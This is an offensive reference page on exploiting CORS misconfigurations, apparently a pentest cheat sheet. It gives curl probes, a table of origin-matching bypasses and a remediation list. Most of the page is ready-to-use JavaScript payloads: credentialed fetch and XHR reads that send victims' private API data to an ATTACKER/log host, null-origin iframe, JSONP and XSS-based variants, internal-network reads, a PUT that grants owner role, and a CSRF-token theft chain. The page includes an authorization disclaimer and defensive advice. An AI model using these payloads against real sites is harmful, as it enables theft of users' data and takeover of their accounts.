---
title: CORS misconfiguration — Reference
brand: CO<span>RS</span>
tagline: CORS reference · by policy
sub: Read the response headers, find who is allowed to read, become that somebody
---
A practical reference for finding and exploiting **CORS misconfigurations**: an API that lets
other websites read what it returns to a signed-in user. Use only on systems you are authorized
to test. `TARGET` is the vulnerable site and `ATTACKER` a server you control.

# How it works, in five lines

```
1. The same-origin policy: a page may SEND requests anywhere, but may only READ answers from its own origin.
2. CORS is the server making exceptions: "pages from this origin may read me".
3. Access-Control-Allow-Origin (ACAO) names the origin. Access-Control-Allow-Credentials: true (ACAC)
   extends the permission to requests that carry cookies.
4. With cookies, ACAO must be one exact origin: "*" is refused by the browser.
5. So servers that want "everybody, with cookies" copy the Origin header into ACAO. That is the bug.
```

Origin means scheme + host + port. `http://a.test`, `https://a.test` and `http://a.test:8080` are
three origins.

# Workflow

```
# 1. Find endpoints that return something private while you are signed in (keys, profile, tokens).
# 2. Ask again with an Origin header and read the answer's headers:
curl -s -i https://TARGET/api/account -H 'Cookie: session=...' -H 'Origin: https://attacker.example' | grep -i '^access-control'

# 3. Try the origins in the table below until you know the rule.
# 4. Build the page, open it in a browser where you are signed in, read the console if it fails.
```

| Origin you send | If it comes back in ACAO (with ACAC: true) | Section |
|---|---|---|
| `https://attacker.example` | Any origin is trusted | [Reflected origin](#reflected-origin) |
| `null` | Sandboxed documents are trusted | [null](#null-origin) |
| `https://TARGET.attacker.example` | Prefix match | [Bad matching](#bad-matching) |
| `https://attackerTARGET` | Suffix match | [Bad matching](#bad-matching) |
| `https://anything.TARGET` | Every subdomain is trusted | [Trusted origin with a bug](#trusted-origin-with-a-bug) |
| `http://TARGET` (plain HTTP) | Trusts an origin that an attacker on the network can forge | [Trusted origin with a bug](#trusted-origin-with-a-bug) |
| nothing, but ACAO is `*` | Readable without cookies | [Wildcard](#wildcard) |

# Reading

## Reflected origin {#reflected-origin}

```
<script>
fetch('https://TARGET/api/account', {credentials: 'include'})
  .then(r => r.text())
  .then(t => fetch('https://ATTACKER/log', {method: 'POST', body: t}));
</script>
```

The same with `XMLHttpRequest`, for old targets:

```
var x = new XMLHttpRequest();
x.onload = function () { new Image().src = 'https://ATTACKER/log?d=' + encodeURIComponent(x.responseText); };
x.open('GET', 'https://TARGET/api/account'); x.withCredentials = true; x.send();
```

## null {#null-origin}

`Origin: null` is sent by sandboxed frames, `data:` and `file:` pages and some redirects.
Developers add it to allowlists to make local files or apps work.

```
<iframe sandbox="allow-scripts" srcdoc="<script>
  fetch('https://TARGET/api/billing', {credentials: 'include'})
    .then(r => r.text())
    .then(t => fetch('https://ATTACKER/log', {method: 'POST', body: t}));
</script>"></iframe>
```

> Leave `allow-same-origin` out: with it the frame gets your page's origin again.

## Bad matching {#bad-matching}

The allowlist is a string comparison written in a hurry. Find which one.

| Check in the code | Origin that passes |
|---|---|
| starts with `https://target.com` | `https://target.com.attacker.example` |
| ends with `target.com` | `https://attackertarget.com` |
| contains `target.com` | `https://target.com.attacker.example` (an origin has no path: the match has to be in the host name) |
| regex with an unescaped dot: `^https://api.target.com$` | `https://apiXtarget.com` |
| regex without anchors | anything that contains a match |

The page has to be served from a host with that name. Register it, or in a lab use a name that
already points to your server: every name under `.localhost` resolves to the loopback address.

```
<script>
if (location.hostname !== 'target.com.attacker.example') {
  location = 'https://target.com.attacker.example' + location.pathname;   // move to the look-alike host
} else {
  fetch('https://target.com/api/domains', {credentials: 'include'})
    .then(r => r.text()).then(t => fetch('https://ATTACKER/log', {method: 'POST', body: t}));
}
</script>
```

## Trusted origin with a bug {#trusted-origin-with-a-bug}

A correct allowlist trusts other sites, and their bugs come with them. A script running on a
trusted origin reads the API as if it were the application itself.

```
# The trusted site has an XSS: send the victim there with your script in the address
https://status.TARGET/?incident=<script>
  fetch('https://TARGET/api/admin', {credentials: 'include'})
    .then(r => r.text()).then(t => fetch('https://ATTACKER/log', {method: 'POST', body: t}))
</script>

# Also worth checking on every trusted origin:
#   a subdomain that points nowhere (takeover) · user uploads served as HTML · an open redirect is not enough
#   plain http:// in the allowlist: anyone on the victim's network can answer for that origin
```

> A payload inside another page's script block must not contain a literal `</script>`. Write
> `<\/script>` or build the string in pieces.

## Wildcard {#wildcard}

`Access-Control-Allow-Origin: *` is fine for public data. It is a finding when the data is
private for another reason than a cookie: the service is on an internal network, on the user's
own machine, or trusts the client's IP address.

```
<script>
// no credentials: the browser's position on the network is the authentication
fetch('http://127.0.0.1:8149/').then(r => r.text())
  .then(t => fetch('https://ATTACKER/log', {method: 'POST', body: t}));
// 10.0.0.5, 192.168.1.1, intranet.corp ... anything the victim can reach and you cannot
</script>
```

Read the front page first, then follow what it lists.

## JSONP: reading without CORS {#jsonp}

Older than CORS and never switched off. If an endpoint wraps its answer in a function you name,
any page can load it as a script and receive the data.

```
<script>function grab(data) { fetch('https://ATTACKER/log', {method: 'POST', body: JSON.stringify(data)}); }</script>
<script src="https://TARGET/api/usage?callback=grab"></script>
```

Look for `callback=`, `jsonp=`, `cb=`, and for `.js` files that contain data about the user.

# Acting

## Writing: PUT, JSON and custom headers {#writing}

Requests that a plain form could not send (methods other than GET and POST, `Content-Type:
application/json`, custom headers) are preceded by a **preflight**: an `OPTIONS` request, without
cookies, asking for permission.

```
curl -s -i -X OPTIONS https://TARGET/api/team/members \
  -H 'Origin: https://attacker.example' \
  -H 'Access-Control-Request-Method: PUT' -H 'Access-Control-Request-Headers: content-type'
# look for: Access-Control-Allow-Origin, -Methods, -Headers, -Credentials
```

If the preflight says yes to your origin, the API can be driven from your page:

```
fetch('https://TARGET/api/team/members', {
  method: 'PUT', credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({member: 'me', role: 'owner'})
});
```

## Read the token, then act {#read-then-act}

Anti-CSRF tokens assume that other sites cannot read the page. With CORS open, they can.

```
fetch('https://TARGET/settings', {credentials: 'include'}).then(r => r.text()).then(page => {
  const token = page.match(/name="csrf" value="([^"]+)"/)[1];
  return fetch('https://TARGET/settings/export', {
    method: 'POST', credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'csrf=' + encodeURIComponent(token)
  });
}).then(r => r.text()).then(t => fetch('https://ATTACKER/log', {method: 'POST', body: t}));
```

# When it does not work

Open **your** page in your own browser, signed in to the target, and read the console.

| Console says | Meaning |
|---|---|
| No 'Access-Control-Allow-Origin' header is present | Your origin is not accepted: look for the rule |
| ...must not be the wildcard '*' when the request's credentials mode is 'include' | Only readable without cookies: drop `credentials` |
| ...'Access-Control-Allow-Credentials' header ... must be 'true' | You can read what an anonymous visitor sees, nothing more |
| The answer is the login page | The cookie did not travel: `SameSite=Lax` or `Strict`, or third-party cookies are blocked in this browser |
| Method PUT is not allowed by Access-Control-Allow-Methods | The preflight does not allow the method |

> Cookies decide half of this. A credentialed cross-site `fetch` only carries cookies marked
> `SameSite=None; Secure`, and only in browsers that still send third-party cookies. A request
> from a sibling subdomain is same-site and always carries them.

# Remediation

- Keep an exact allowlist of origins and compare whole strings. No prefix, suffix or regex shortcuts.
- Never reflect the Origin header, and never put `null` in the list.
- Send `Access-Control-Allow-Credentials: true` only where a trusted origin really needs cookies.
- `Vary: Origin` whenever the answer depends on the Origin, so caches do not mix them up.
- Trusting an origin means trusting every bug on it: keep the list short.
- Internal and local services need authentication of their own. `*` plus "nobody can reach it" is
  not access control, because the user's browser can reach it.
- Remove JSONP endpoints. Session cookies: `SameSite=Lax` or `Strict` unless cross-site use is a
  feature.
